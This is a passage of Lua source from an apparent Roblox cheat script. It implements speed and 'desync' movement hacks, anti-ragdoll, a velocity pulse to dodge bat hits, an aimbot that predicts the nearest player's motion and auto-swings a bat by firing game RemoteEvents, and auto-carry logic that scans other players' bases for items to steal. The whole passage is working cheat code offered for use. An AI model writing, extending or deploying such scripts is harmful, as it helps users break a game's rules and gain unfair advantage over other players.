	else
		laggerEnabled = (mode == "Lagger")
	end
	if mode == "Normal" then
		speedToggled = normalCarryManualOverride and normalCarrySelected or false
		toggleStates["Carry Speed"] = speedToggled
	elseif mode == "Lagger" then
		speedToggled = laggerCarryManualOverride and laggerCarrySelected or false
		toggleStates["Carry Speed"] = speedToggled
	end
	if toggleVisualUpdaters["Carry Speed"] then pcall(toggleVisualUpdaters["Carry Speed"]) end
	for _, ref in ipairs(_speedCardRefs or {}) do
	if ref.updateVisual then pcall(ref.updateVisual) end
	end
	saveConfig()
	pcall(function() if _G.__refreshSpeedBillboards then _G.__refreshSpeedBillboards() end end)
	end
	FeaturePostToggle["Lagger"] = function(on)
		if _L.unloading then return end
		if on then selectMode("Lagger") elseif selectedMode == "Lagger" then selectMode("Normal") end
	end
	FeatureToggles = FeatureToggles or {}
	FeatureToggles["SelectNormalMode"] = function()
		if toggleSpeedPair then return toggleSpeedPair("Normal") end
		return selectMode("Normal")
	end
	FeatureToggles["Auto Left"] = function()
		if _G.__ExoticAutoplaySideToggle then pcall(_G.__ExoticAutoplaySideToggle, "left") end
	end
	FeatureToggles["Auto Right"] = function()
		if _G.__ExoticAutoplaySideToggle then pcall(_G.__ExoticAutoplaySideToggle, "right") end
	end
	FeatureToggles["SelectLaggerMode"] = function()
		if toggleSpeedPair then return toggleSpeedPair("Lagger") end
		return selectMode("Lagger")
	end
	FeatureToggles["SelectDesyncMode"] = function() selectMode("Desync") end
	FeatureToggles["Toggle UI"] = function()
	if _G.__setPanelVisible then
	_G.__setPanelVisible(not Panel.Visible)
	else
	panelVisible = not Panel.Visible
	Panel.Visible = panelVisible
	toggleStates["Toggle UI"] = panelVisible
	end
	if toggleVisualUpdaters["Toggle UI"] then toggleVisualUpdaters["Toggle UI"]() end
	saveConfig()
	end
	_G._RvRefreshSpeedModes = function()
		_G._RaVeSpeedMethod = "V1"
		carrySpeedMode = "v1"
		laggerEnabled = (selectedMode == "Lagger")
		pcall(function() if _G.__refreshSpeedBoost then _G.__refreshSpeedBoost() end end)
		pcall(function() if _G.__refreshSpeedBillboards then _G.__refreshSpeedBillboards() end end)
	end
	function _L.getSelectedBoostSpeed()
	if selectedMode == "Lagger" or laggerEnabled then
	return speedValues.LaggerBoost or laggerSpeed
	elseif selectedMode == "Desync" then
	return speedValues.DesyncBoost or normalSpeed
	end
	for _, cs in ipairs(customSpeeds) do
	if selectedMode == cs.name then return cs.boost end
	end
	return speedValues.NormalBoost or normalSpeed
	end
	local AntiRagdollState = {
		enabled = false,
		conn = nil,
		ResetCooldown = 0,
	}
	function _L.stopAntiRagdoll()
		AntiRagdollState.enabled = false
		if AntiRagdollState.conn then
			pcall(function() AntiRagdollState.conn:Disconnect() end)
			AntiRagdollState.conn = nil
		end
	end
	function _L.startAntiRagdoll()
		if AntiRagdollState.conn then return end
		AntiRagdollState.enabled = true
		AntiRagdollState.conn = RunService.Heartbeat:Connect(function()
			if not AntiRagdollState.enabled or not toggleStates["Anti Ragdoll"] then return end
			local character = Player.Character
			if not character then return end
			local humanoid = character:FindFirstChildOfClass("Humanoid")
			local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
			if not humanoid or not humanoidRootPart or humanoid.Health <= 0 then return end
			if _G.dropActive or _G.__ExoticDropActive then return end
			local state = humanoid:GetState()
			local currentTime = tick()
			if state == Enum.HumanoidStateType.Physics
				or state == Enum.HumanoidStateType.Ragdoll
				or state == Enum.HumanoidStateType.FallingDown
				or humanoid.PlatformStand then
				if currentTime - AntiRagdollState.ResetCooldown > 0.15 then
					AntiRagdollState.ResetCooldown = currentTime
					pcall(function()
						humanoid:ChangeState(Enum.HumanoidStateType.GettingUp)
						humanoidRootPart.AssemblyLinearVelocity = Vector3.zero
						humanoidRootPart.AssemblyAngularVelocity = Vector3.zero
						pcall(function()
							humanoidRootPart.Velocity = Vector3.zero
							humanoidRootPart.RotVelocity = Vector3.zero
						end)
						local cache = AntiRagdollState.jointCache
						if not cache or cache.char ~= character then
							local joints = {}
							for _, descendant in ipairs(character:GetDescendants()) do
								if descendant:IsA("Motor6D") or descendant:IsA("Constraint") then
									joints[#joints + 1] = descendant
								end
							end
							cache = { char = character, joints = joints }
							AntiRagdollState.jointCache = cache
						end
						for _, joint in ipairs(cache.joints) do
							if joint and joint.Parent then pcall(function() joint.Enabled = true end) end
						end
						if workspace.CurrentCamera then
							workspace.CurrentCamera.CameraSubject = humanoid
						end
						if AntiRagdollState.controlModule == nil then
							local playerModule = Player:FindFirstChild("PlayerScripts")
								and Player.PlayerScripts:FindFirstChild("PlayerModule")
							if playerModule then
								local ok, controlModule = pcall(function()
									return require(playerModule:FindFirstChild("ControlModule"))
								end)
								AntiRagdollState.controlModule = (ok and controlModule) or false
							end
						end
						local controlModule = AntiRagdollState.controlModule
						if controlModule and controlModule.Enable then
							pcall(function() controlModule:Enable() end)
						end
						humanoid.AutoRotate = true
						humanoid.PlatformStand = false
						humanoid.Sit = false
					end)
				end
			end
		end)
		if _G.__ExoticTrackConn then _G.__ExoticTrackConn(AntiRagdollState.conn) end
	end
	_G.__ExoticTrackStopper(_L.stopAntiRagdoll)
	FeaturePostToggle["Anti Ragdoll"] = function(active)
		if active then _L.startAntiRagdoll() else _L.stopAntiRagdoll() end
	end
	_G.__ExoticTrackConn(Player.CharacterAdded:Connect(function()
	task.wait(0.5)
	if toggleStates["Anti Ragdoll"] then
		_L.stopAntiRagdoll()
		_L.startAntiRagdoll()
	end
	end))
if toggleStates["Anti Ragdoll"] then _L.startAntiRagdoll() end
	-- Bubble Anti Bat. One heartbeat / render pair, with no suspended waits to
	-- write old motion after a toggle, a character change or a script reload.
	do
		local heartbeat, render, added, character, controls
		local joints = {}
		local pulseRoot, saved
		local PULSE = 1000
		local function isPulsing(root, velocity)
			return root == pulseRoot and velocity.X == PULSE and velocity.Z == PULSE
		end
		-- The rollback sampler must see the actual horizontal movement, not our pulse.
		function _L.motionSample(root)
			local v = root.AssemblyLinearVelocity
			if isPulsing(root, v) then return Vector3.new(saved.X, v.Y, saved.Z) end
			return v
		end
		local function restorePulse()
			if not pulseRoot then return end
			local part, before = pulseRoot, saved
			local current = part.Parent and part.AssemblyLinearVelocity
			local restore = current and isPulsing(part, current)
			pulseRoot, saved = nil, nil
			-- Don't overwrite a movement change from Fall while the pulse was active.
			if restore then part.AssemblyLinearVelocity = Vector3.new(before.X, current.Y, before.Z) end
		end
		_L.restoreAntiBatPulse = restorePulse
		local function rememberJoint(obj)
			if obj:IsA("Motor6D") then joints[obj] = true end
		end
		local function setCharacter(char)
			if character == char then return end
			restorePulse()
			if added then added:Disconnect(); added = nil end
			character = char
			table.clear(joints)
			if not char then return end
			for _, obj in ipairs(char:GetDescendants()) do rememberJoint(obj) end
			added = char.DescendantAdded:Connect(rememberJoint)
		end
		local function restoreControls(char)
			if not controls then
				local scripts = Player:FindFirstChild("PlayerScripts")
				local module = scripts and scripts:FindFirstChild("PlayerModule")
				local control = module and module:FindFirstChild("ControlModule")
				if control then
					local ok, result = pcall(require, control)
					if ok then controls = result end
				end
			end
			if controls and controls.Enable and char == character and heartbeat then pcall(controls.Enable, controls) end
		end
		local function step()
			restorePulse()
			if not toggleStates["Anti Bat"] or not exoticRuntimeState.alive then return end
			local char = Player.Character
			setCharacter(char)
			if not char or _G.dropActive or _G.IsDropping or _G.__ExoticDropActive or _G.__ExoticInstaResetBusy then return end
			local root = char:FindFirstChild("HumanoidRootPart")
			local hum = char:FindFirstChildOfClass("Humanoid")
			if not root or not hum or hum.Health <= 0 or hum.Sit or root.Anchored then return end
			for joint in pairs(joints) do
				if not joint:IsDescendantOf(char) then joints[joint] = nil
				elseif not joint.Enabled then joint.Enabled = true end
			end
			local state = hum:GetState()
			if state == Enum.HumanoidStateType.Physics or state == Enum.HumanoidStateType.Ragdoll
				or state == Enum.HumanoidStateType.FallingDown then
				hum.PlatformStand = false
				hum:ChangeState(Enum.HumanoidStateType.Running)
				root.AssemblyLinearVelocity, root.AssemblyAngularVelocity = Vector3.zero, Vector3.zero
				if workspace.CurrentCamera then workspace.CurrentCamera.CameraSubject = hum end
				task.defer(restoreControls, char)
				return
			end
			pulseRoot, saved = root, root.AssemblyLinearVelocity
			root.AssemblyLinearVelocity = Vector3.new(PULSE, saved.Y, PULSE)
		end
		local function stop()
			if heartbeat then heartbeat:Disconnect(); heartbeat = nil end
			if render then render:Disconnect(); render = nil end
			restorePulse()
			setCharacter(nil)
		end
		FeaturePostToggle["Anti Bat"] = function(active)
			toggleStates["Anti Bat"] = active == true
			if not active or not exoticRuntimeState.alive then stop(); return end
			if heartbeat then return end
			setCharacter(Player.Character)
			render = RunService.RenderStepped:Connect(restorePulse)
			heartbeat = RunService.Heartbeat:Connect(step)
		end
		_G.__ExoticTrackStopper(stop)
		if toggleStates["Anti Bat"] then FeaturePostToggle["Anti Bat"](true) end
	end
	-- End Bubble Anti Bat.
	do
		local Players_ = game:GetService("Players")
		local RS = game:GetService("RunService")
		local Stats_ = game:GetService("Stats")
		local CFG = {
			FOLLOW_SPEED = 55, ACTIVATE_DISTANCE = 13, MIN_FOLLOW_DISTANCE = 1,
			PREDICTION_TIME = 0.22, PREDICT_AHEAD = 3,
			MAX_VELOCITY_CHANGE = 150, VELOCITY_SMOOTHING = 0.2, MAX_HORIZONTAL_VELOCITY = 80,
			SERVER_TICKRATE = 1 / 60, MIN_PING_COMPENSATION = 0.03, MAX_PING_COMPENSATION = 0.25,
			ACCELERATION_PREDICTION_WEIGHT = 0.3, DIRECTION_CHANGE_DETECTION_TIME = 0.12,
			QUICK_DIRECTION_CHANGE_MULTIPLIER = 1.5, GRAVITY = 196.2, AIR_CONTROL_FACTOR = 0.8,
			MIN_AIRBORNE_TIME = 0.08, SWING_COOLDOWN = 0.08,
		}
		local HP = {
			conn = nil, mode = nil, prevAuto = nil,
			targetPlayer = nil, lastTargetPos = nil,
			targetVelocity = Vector3.zero, smoothedVelocity = Vector3.zero,
			accelerationHistory = {}, aerialVelocityHistory = {},
			previousDirection = nil, lastDirectionChangeTime = 0, airborneTime = 0,
			lastActivationTime = 0, currentPing = 0.1, realPingMs = 0,
			swingLocked = false, nextSwingAt = 0, tpHitCooldown = false,
		}
		local function getAverage(list)
			if #list == 0 then return Vector3.zero end
			local sum = Vector3.zero
			for _, v in ipairs(list) do sum = sum + v end
			return sum / #list
		end
		local function addToHistory(list, value, maxSize)
			table.insert(list, value)
			if #list > maxSize then table.remove(list, 1) end
		end
		local function resetHP()
			HP.targetPlayer = nil; HP.lastTargetPos = nil
			HP.targetVelocity = Vector3.zero; HP.smoothedVelocity = Vector3.zero
			HP.accelerationHistory = {}; HP.aerialVelocityHistory = {}
			HP.previousDirection = nil; HP.airborneTime = 0
		end
		local function isBatTool(t)
			if not t or not t:IsA("Tool") then return false end
			local n = string.lower(t.Name)
			return n:find("bat", 1, true) ~= nil or n:find("slap", 1, true) ~= nil
		end
		local function findBatTool(equip)
			local c = Player.Character
			if not c then return nil end
			for _, ch in ipairs(c:GetChildren()) do if isBatTool(ch) then return ch end end
			local bp = Player:FindFirstChildOfClass("Backpack")
			if bp then
				for _, ch in ipairs(bp:GetChildren()) do
					if isBatTool(ch) then
						local hum = c:FindFirstChildOfClass("Humanoid")
						if equip and hum then pcall(function() hum:EquipTool(ch) end) end
						return ch
					end
				end
			end
			return nil
		end
		local function findNearestEnemy(myRoot)
			local best, bd = nil, math.huge
			for _, p in ipairs(Players_:GetPlayers()) do
				if p ~= Player and p.Character then
					local tr = p.Character:FindFirstChild("HumanoidRootPart")
					local th = p.Character:FindFirstChildOfClass("Humanoid")
					if tr and th and th.Health > 0 then
						local d = (tr.Position - myRoot.Position).Magnitude
						if d < bd then bd = d; best = p end
					end
				end
			end
			return best, bd
		end
		local function updatePing()
			local ok, ms = pcall(function()
				return Stats_.Network.ServerStatsItem["Data Ping"]:GetValue()
			end)
			if ok and type(ms) == "number" then HP.realPingMs = math.floor(ms) end
			HP.currentPing = math.clamp(HP.realPingMs / 1000, CFG.MIN_PING_COMPENSATION, CFG.MAX_PING_COMPENSATION)
		end
		local function bypassSwing()
			local now = tick()
			if HP.swingLocked or now < HP.nextSwingAt then return end
			HP.swingLocked = true
			HP.nextSwingAt = now + CFG.SWING_COOLDOWN
			pcall(function()
				local c = Player.Character
				if not c then return end
				local bat = findBatTool(false)
				if not bat then return end
				if bat.Parent ~= c then
					local hum = c:FindFirstChildOfClass("Humanoid")
					if hum then hum:EquipTool(bat) end
				end
				bat:Activate()
				local ev = bat:FindFirstChildWhichIsA("RemoteEvent")
				if ev then ev:FireServer() end
			end)
			task.delay(CFG.SWING_COOLDOWN, function() HP.swingLocked = false end)
		end
		local function stopHP()
			if HP.conn then HP.conn:Disconnect(); HP.conn = nil end
			local wasBypass = HP.mode == "Bypass"
			HP.mode = nil
			resetHP()
			HP.swingLocked = false; HP.tpHitCooldown = false
			local c = Player.Character
			local hrp = c and c:FindFirstChild("HumanoidRootPart")
			if hrp then
				pcall(function() hrp.AssemblyLinearVelocity = Vector3.zero; hrp.AssemblyAngularVelocity = Vector3.zero end)
			end
			local hum = c and c:FindFirstChildOfClass("Humanoid")
			if hum and HP.prevAuto ~= nil then hum.AutoRotate = HP.prevAuto end
			HP.prevAuto = nil
		end
		local function stepNormal()
			local c = Player.Character
			local hrp = c and c:FindFirstChild("HumanoidRootPart")
			local hum = c and c:FindFirstChildOfClass("Humanoid")
			if not hrp or not hum then return end
			local target = nil
			do
				local best = math.huge
				for _, p in ipairs(Players_:GetPlayers()) do
					if p ~= Player and p.Character then
						local tr = p.Character:FindFirstChild("HumanoidRootPart")
						local th = p.Character:FindFirstChildOfClass("Humanoid")
						if tr and th and th.Health > 0 then
							local d = (tr.Position - hrp.Position).Magnitude
							if d < best then best = d; target = tr end
						end
					end
				end
			end
			if not target then return end
			hum.AutoRotate = false
			if not c:FindFirstChildOfClass("Tool") then
				local bat = findBatTool(false)
				if bat then pcall(function() hum:EquipTool(bat) end) end
			end
			local aimSpd = 58
			pcall(function() aimSpd = tonumber(speedValues.CypherAimbotApproachSpeed) or 58 end)
			aimSpd = math.clamp(aimSpd, 1, 200)
			local pos = hrp.Position
			local tpos = target.Position
			local tvel = target.AssemblyLinearVelocity or Vector3.zero
			local d = tpos + tvel * 0.14 + target.CFrame.LookVector * 0.3 - pos
			local flat = Vector3.new(d.X, 0, d.Z)
			local unit = flat.Magnitude > 0 and flat.Unit or Vector3.zero
			local yv = (tpos.Y + 3.7 - pos.Y) * 19.5 + tvel.Y * 0.8
			if hum.FloorMaterial ~= Enum.Material.Air then yv = math.max(yv, 13) end
			hrp.AssemblyLinearVelocity = hrp.AssemblyLinearVelocity:Lerp(
				Vector3.new(unit.X * aimSpd, math.clamp(yv, -70, 110), unit.Z * aimSpd), 0.8)
			local lead = tpos + tvel * math.clamp(tvel.Magnitude / 140, 0.05, 0.2)
			if (lead - pos).Magnitude > 0.4 then
				local cf = CFrame.lookAt(pos, lead)
				local rx, ry, rz = (hrp.CFrame:Inverse() * cf):ToEulerAnglesXYZ()
				hrp.AssemblyAngularVelocity = hrp.CFrame:VectorToWorldSpace(Vector3.new(
					math.clamp(rx, -1.6, 1.6) * 42,
					math.clamp(ry, -1.6, 2.5) * 42,
					math.clamp(rz, -1.6, 2.5) * 42))
			end
			if (hrp.Position - target.Position).Magnitude <= 8 then
				pcall(function()
					local cur = c:FindFirstChildOfClass("Tool")
					if cur and not isBatTool(cur) then return end
					local bat = findBatTool(false)
					if not bat then return end
					if bat.Parent ~= c then hum:EquipTool(bat) end
					if bat.Parent == c then bat:Activate() end
				end)
			end
		end
		local function stepBypass(dt)
			local followSpeed = 55
			pcall(function() followSpeed = tonumber(speedValues.CypherAimbotApproachSpeed) or 55 end)
			local c = Player.Character
			if not c then return end
			local myRoot = c:FindFirstChild("HumanoidRootPart")
			local myHum = c:FindFirstChildOfClass("Humanoid")
			if not myRoot or not myHum or myHum.Health <= 0 then return end
			myHum.AutoRotate = false
			if not c:FindFirstChildOfClass("Tool") then
				local bat = findBatTool(false)
				if bat and bat.Parent ~= c then pcall(function() myHum:EquipTool(bat) end) end
			end
			local target = findNearestEnemy(myRoot)
			if not target or not target.Character then resetHP(); return end
			local targetRoot = target.Character:FindFirstChild("HumanoidRootPart")
			local targetHum = target.Character:FindFirstChildOfClass("Humanoid")
			if not targetRoot or not targetHum or targetHum.Health <= 0 then resetHP(); return end
			if HP.targetPlayer ~= target then resetHP() end
			HP.targetPlayer = target
			updatePing()
			local targetPos = targetRoot.Position
			local dtc = math.max(dt, 1 / 240)
			if HP.lastTargetPos then
				local instantVel = (targetPos - HP.lastTargetPos) / dtc
				local accel = instantVel - HP.targetVelocity
				if accel.Magnitude > CFG.MAX_VELOCITY_CHANGE then
					instantVel = HP.targetVelocity + accel.Unit * CFG.MAX_VELOCITY_CHANGE
				end
				local hv = Vector3.new(instantVel.X, 0, instantVel.Z)
				if hv.Magnitude > CFG.MAX_HORIZONTAL_VELOCITY then
					hv = hv.Unit * CFG.MAX_HORIZONTAL_VELOCITY
					instantVel = Vector3.new(hv.X, instantVel.Y, hv.Z)
				end
				addToHistory(HP.accelerationHistory, (instantVel - HP.targetVelocity) / dtc, 4)
				HP.targetVelocity = instantVel
				HP.smoothedVelocity = HP.smoothedVelocity:Lerp(instantVel, CFG.VELOCITY_SMOOTHING)
			end
			HP.lastTargetPos = targetPos
			local isAirborne = targetHum.FloorMaterial == Enum.Material.Air
			HP.airborneTime = isAirborne and (HP.airborneTime + dtc) or 0
			if isAirborne and HP.airborneTime >= CFG.MIN_AIRBORNE_TIME then
				addToHistory(HP.aerialVelocityHistory, HP.targetVelocity, 6)
			elseif not isAirborne then
				HP.aerialVelocityHistory = {}
			end
			local smoothedVel = HP.smoothedVelocity
			if isAirborne and #HP.aerialVelocityHistory > 0 then
				local avgAerial = getAverage(HP.aerialVelocityHistory)
				smoothedVel = Vector3.new(avgAerial.X, HP.targetVelocity.Y, avgAerial.Z) * CFG.AIR_CONTROL_FACTOR
			end
			local isQuickTurn = false
			local hTarget = Vector3.new(HP.targetVelocity.X, 0, HP.targetVelocity.Z)
			if hTarget.Magnitude > 5 then
				local newDir = hTarget.Unit
				if HP.previousDirection and HP.previousDirection:Dot(newDir) < 0.5 then
					isQuickTurn = (tick() - HP.lastDirectionChangeTime) < CFG.DIRECTION_CHANGE_DETECTION_TIME
					HP.lastDirectionChangeTime = tick()
				end
				HP.previousDirection = newDir
			end
			local serverDelay = HP.currentPing + CFG.SERVER_TICKRATE
			local adjustedDelay = isQuickTurn and (serverDelay * CFG.QUICK_DIRECTION_CHANGE_MULTIPLIER) or serverDelay
			local avgAccel = getAverage(HP.accelerationHistory)
			local accelContribution = avgAccel * CFG.ACCELERATION_PREDICTION_WEIGHT * (adjustedDelay * adjustedDelay * 0.5)
			local predictedPos = targetPos + smoothedVel * adjustedDelay + accelContribution
			local predictionTime = CFG.PREDICTION_TIME * 1.1
			if isAirborne then
				predictedPos = predictedPos + smoothedVel * predictionTime
					+ Vector3.new(0, -0.5 * CFG.GRAVITY * predictionTime * predictionTime, 0)
			else
				predictedPos = predictedPos + smoothedVel * predictionTime
			end
			local hs = Vector3.new(smoothedVel.X, 0, smoothedVel.Z)
			if hs.Magnitude > 1 then predictedPos = predictedPos + hs.Unit * CFG.PREDICT_AHEAD end
			local direction = predictedPos - myRoot.Position
			if direction.Magnitude >= 0.01 then
				local cross = myRoot.CFrame.LookVector:Cross(direction.Unit)
				local angle = math.asin(math.clamp(cross.Magnitude, -1, 1))
				myRoot.AssemblyAngularVelocity = cross.Magnitude > 0.01 and cross.Unit * angle * 80 or Vector3.zero
			end
			if (targetPos - myRoot.Position).Magnitude <= CFG.ACTIVATE_DISTANCE then
				if tick() - HP.lastActivationTime >= 0.3 then
					bypassSwing()
					HP.lastActivationTime = tick()
				end
			end
			if direction.Magnitude > CFG.MIN_FOLLOW_DISTANCE then
				myRoot.AssemblyLinearVelocity = direction.Unit * followSpeed
			else
				local cv = myRoot.AssemblyLinearVelocity
				myRoot.AssemblyLinearVelocity = Vector3.new(0, cv.Y * 0.5, 0)
			end
		end
		local function startHP(mode)
			stopHP()
			HP.mode = mode
			resetHP()
			HP.lastActivationTime = 0
			local c = Player.Character
			local hum = c and c:FindFirstChildOfClass("Humanoid")
			if hum then HP.prevAuto = hum.AutoRotate end
			if mode == "Normal" then
				HP.conn = RS.RenderStepped:Connect(function() pcall(stepNormal) end)
			else
				HP.conn = RS.RenderStepped:Connect(function(dt) pcall(stepBypass, dt) end)
			end
			if _G.__ExoticTrackConn then _G.__ExoticTrackConn(HP.conn) end
		end
		_G.__ExoticTrackStopper(stopHP)
		_G.__ExoticHPStart = startHP
		_G.__ExoticHPStop = stopHP
		toggleStates["High Ping Normal"] = false
		toggleStates["High Ping Bypass"] = false
	end
	function _L.getSelectedStealSpeed()
	if selectedMode == "Lagger" or laggerEnabled then
	return speedValues.LaggerSteal or speedValues.LaggerCarrySpeed or 24.5
	elseif selectedMode == "Desync" then
	return speedValues.DesyncSteal or carrySpeed
	end
	for _, cs in ipairs(customSpeeds) do
	if selectedMode == cs.name then return cs.steal end
	end
	return speedValues.NormalSteal or carrySpeed
	end
	_G.__ExoticAutoCarryMode = (_G.__ExoticAutoCarryMode == "SOFT") and "SOFT" or "NORMAL"
	local autoCarrySoft = _G.__ExoticAutoCarrySoft or { radius = 9.5, animals = {}, lastScan = 0, scanInterval = 2 }
	_G.__ExoticAutoCarrySoft = autoCarrySoft
	local autoCarryAS = _G.__ExoticAutoCarryAS or { wasLow = false, locked = false, savedSpeedToggled = nil, savedCarry = nil }
	_G.__ExoticAutoCarryAS = autoCarryAS
	local autoCarryLatched = false
	_L.autoCarryCheckAt = 0
	_L.autoCarryIsCarrying = false
	function _L.scanAutoCarryAnimals()
		local now = tick()
		if (now - (autoCarrySoft.lastScan or 0)) < (autoCarrySoft.scanInterval or 2) then return end
		autoCarrySoft.lastScan = now
		local list = {}
		local plots = workspace:FindFirstChild("Plots")
		if not plots then autoCarrySoft.animals = list; return end
		for _, plot in ipairs(plots:GetChildren()) do
			if plot:IsA("Model") then
				local mine = false
				local sign = plot:FindFirstChild("PlotSign")
				local yourBase = sign and sign:FindFirstChild("YourBase")
				if yourBase and yourBase:IsA("BillboardGui") and yourBase.Enabled == true then mine = true end
				if not mine then
					local podiums = plot:FindFirstChild("AnimalPodiums")
					if podiums then
						for _, podium in ipairs(podiums:GetChildren()) do
							if podium:IsA("Model") then
								local base = podium:FindFirstChild("Base")
								local spawn = base and base:FindFirstChild("Spawn")
								if spawn and spawn:IsA("BasePart") then list[#list + 1] = spawn.Position end
							end
						end
					end
				end
			end
		end
		autoCarrySoft.animals = list
	end
	function _L.autoCarryNearTarget()
		_L.scanAutoCarryAnimals()
		local char = Player.Character
		local root = char and (char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("UpperTorso"))
		if not root then return false end
		local best, rp = math.huge, root.Position
		for _, pos in ipairs(autoCarrySoft.animals) do
			local d = (rp - pos).Magnitude
			if d < best then best = d end
		end
		return best <= (tonumber(autoCarrySoft.radius) or 9.5)
	end
	function _L.detectAutoCarry()
		local now = tick()
		if now - _L.autoCarryCheckAt < 0.05 then return _L.autoCarryIsCarrying end
		_L.autoCarryCheckAt = now
		local char = Player.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		local carrying = hum and hum.WalkSpeed > 0 and hum.WalkSpeed < 25
		if not carrying then
			carrying = Player:GetAttribute("Stealing") == true
				or (char and char:GetAttribute("Stealing") == true)
				or false
		end
		_L.autoCarryIsCarrying = carrying == true
		return _L.autoCarryIsCarrying
	end
	function _L.applyAutoCarryLock(wantCarry)
		if wantCarry then
			if not autoCarryAS.locked then
				autoCarryAS.savedSpeedToggled = speedToggled == true
				autoCarryAS.savedCarry = toggleStates["Carry Speed"] == true
			end
			autoCarryAS.locked = true
			if not speedToggled then
				speedToggled = true
				toggleStates["Carry Speed"] = true
				if toggleVisualUpdaters["Carry Speed"] then pcall(toggleVisualUpdaters["Carry Speed"]) end
				if not toggleStates["Speed Boost"] then
					toggleStates["Speed Boost"] = true
					if FeaturePostToggle["Speed Boost"] then pcall(FeaturePostToggle["Speed Boost"], true) end
				end
				if _G.__refreshSpeedBoost then pcall(_G.__refreshSpeedBoost) end
			end
			autoCarryLatched = true
		else
			if autoCarryAS.locked then
				autoCarryAS.locked = false
				if autoCarryAS.savedSpeedToggled == false or autoCarryAS.savedCarry == false then
					speedToggled = false
					toggleStates["Carry Speed"] = false
					if toggleVisualUpdaters["Carry Speed"] then pcall(toggleVisualUpdaters["Carry Speed"]) end
					if _G.__refreshSpeedBoost then pcall(_G.__refreshSpeedBoost) end
				end
				autoCarryAS.savedSpeedToggled = nil
				autoCarryAS.savedCarry = nil
			end
			autoCarryLatched = false
		end
	end
	function _L.updateAutoSwitchToCarry()
		if not toggleStates["Auto Carry Speed"] then
			if autoCarryAS.locked then _L.applyAutoCarryLock(false) end
			autoCarryAS.wasLow = false
			return
		end
		local isLow = _L.detectAutoCarry()
		if _G.__ExoticAutoCarryMode == "SOFT" then
			isLow = isLow or _L.autoCarryNearTarget()
		end
		if isLow == autoCarryAS.wasLow then return end
		autoCarryAS.wasLow = isLow
		_L.applyAutoCarryLock(isLow)
	end
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect(function()
		_L.updateAutoSwitchToCarry()
	end))
	function _L.getManualCarryChoiceForActiveFamily()
		if selectedMode == "Lagger" or laggerEnabled then
			if laggerCarryManualOverride then return laggerCarrySelected end
		elseif selectedMode == "Normal" then
			if normalCarryManualOverride then return normalCarrySelected end
		end
		return nil
	end
	function _L.setManualCarryChoice(mode, carry)
		if mode == "Normal" then
			normalCarryManualOverride = true
			normalCarrySelected = carry == true
		elseif mode == "Lagger" then
			laggerCarryManualOverride = true
			laggerCarrySelected = carry == true
		end
	end
	local function setActivePairManualChoice(carry)
		if selectedMode == "Lagger" or laggerEnabled then
			_L.setManualCarryChoice("Lagger", carry)
		elseif selectedMode == "Normal" then
			_L.setManualCarryChoice("Normal", carry)
		end
	end
	local function shouldUseStealSpeed(isStealing)
		local manualChoice = _L.getManualCarryChoiceForActiveFamily()
		if manualChoice == true then return true end
		if speedToggled then return true end
		if not toggleStates["Auto Carry Speed"] then autoCarryLatched = false; return false end
		local carrying = isStealing or _L.detectAutoCarry()
		if _G.__ExoticAutoCarryMode == "SOFT" and _L.autoCarryNearTarget() then carrying = true end
		if carrying then autoCarryLatched = true; return true end
		if autoCarryLatched and _L.detectAutoCarry() then return true end
		autoCarryLatched = false
		return false
	end
	function _L.updateAutoSpeedMethod(isStealing)
		-- Speed cycle locked to V1; steal only flips carry flag via shouldUseStealSpeed
		_G._RaVeSpeedMethod = "V1"
		carrySpeedMode = "v1"
		return false
	end
	toggleSpeedPair = function(mode)
		if mode ~= "Normal" and mode ~= "Lagger" then return false end
		local isActivePair = selectedMode == mode
		local currentCarry = false
		if mode == "Normal" then
			if normalCarryManualOverride then
				currentCarry = normalCarrySelected
			elseif isActivePair then
				currentCarry = shouldUseStealSpeed(Player:GetAttribute("Stealing") == true)
			end
		else
			if laggerCarryManualOverride then
				currentCarry = laggerCarrySelected
			elseif isActivePair then
				currentCarry = shouldUseStealSpeed(Player:GetAttribute("Stealing") == true)
			end
		end
		local nextCarry = not currentCarry
		_L.setManualCarryChoice(mode, nextCarry)
		if selectedMode ~= mode then selectMode(mode) end
		toggleStates["Speed Boost"] = true
		speedToggled = nextCarry
		toggleStates["Carry Speed"] = nextCarry
		if toggleVisualUpdaters["Carry Speed"] then pcall(toggleVisualUpdaters["Carry Speed"]) end
		if _G.__refreshSpeedBoost then pcall(_G.__refreshSpeedBoost) end
		_L.updateAutoSpeedMethod(Player:GetAttribute("Stealing") == true)
		if _G.__refreshSpeedBillboards then pcall(_G.__refreshSpeedBillboards) end
		pcall(saveConfig)
		return nextCarry
	end
	local function toggleCarrySpeedMode()
		-- Visible Hub speedCycleMode V1: simple carry toggle
		_G._RaVeSpeedMethod = "V1"
		carrySpeedMode = "v1"
		speedToggled = not speedToggled
		local nextCarry = speedToggled
		_L.setManualCarryChoice(selectedMode == "Lagger" and "Lagger" or "Normal", nextCarry)
		if not nextCarry and (selectedMode == "Lagger" or laggerEnabled) then
			_L.setManualCarryChoice("Normal", false)
			selectMode("Normal")
		end
		toggleStates["Carry Speed"] = nextCarry
		toggleStates["Speed Boost"] = true
		if _G.__refreshSpeedBoost then pcall(_G.__refreshSpeedBoost) end
		if toggleVisualUpdaters["Carry Speed"] then pcall(toggleVisualUpdaters["Carry Speed"]) end
		pcall(function() if _G.__refreshSpeedBillboards then _G.__refreshSpeedBillboards() end end)
		pcall(saveConfig)
		return nextCarry
	end
	do
	-- ============================================================
	-- Visible Hub speed logic (player movement only) — speed cycle V1
	-- Copied line-by-line from Visible Hub applyASVelocitySpeed / applyVelocitySpeed
	-- ============================================================
	_G._RaVeSpeedMethod = "V1"
	_G._VynxSpeedMethod = "V1"
	_G._AdaptSpeedMethod = "V1"
	carrySpeedMode = "v1"
	local speedCycleMode = "V1"

	local function resetSpeedMovement()
		lastMoveDir = Vector3.zero
	end
	_G.__ExoticResetSpeedDirection = function()
		lastMoveDir = Vector3.zero
		local character = Player.Character
		local humanoid = character and character:FindFirstChildOfClass("Humanoid")
		local root = character and character:FindFirstChild("HumanoidRootPart")
		if humanoid and root and humanoid.MoveDirection.Magnitude <= 0.05 then
			root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
		end
	end

	-- Visible Hub isRagdollState
	local function isRagdollState(hum)
		if not hum then return true end
		local st = hum:GetState()
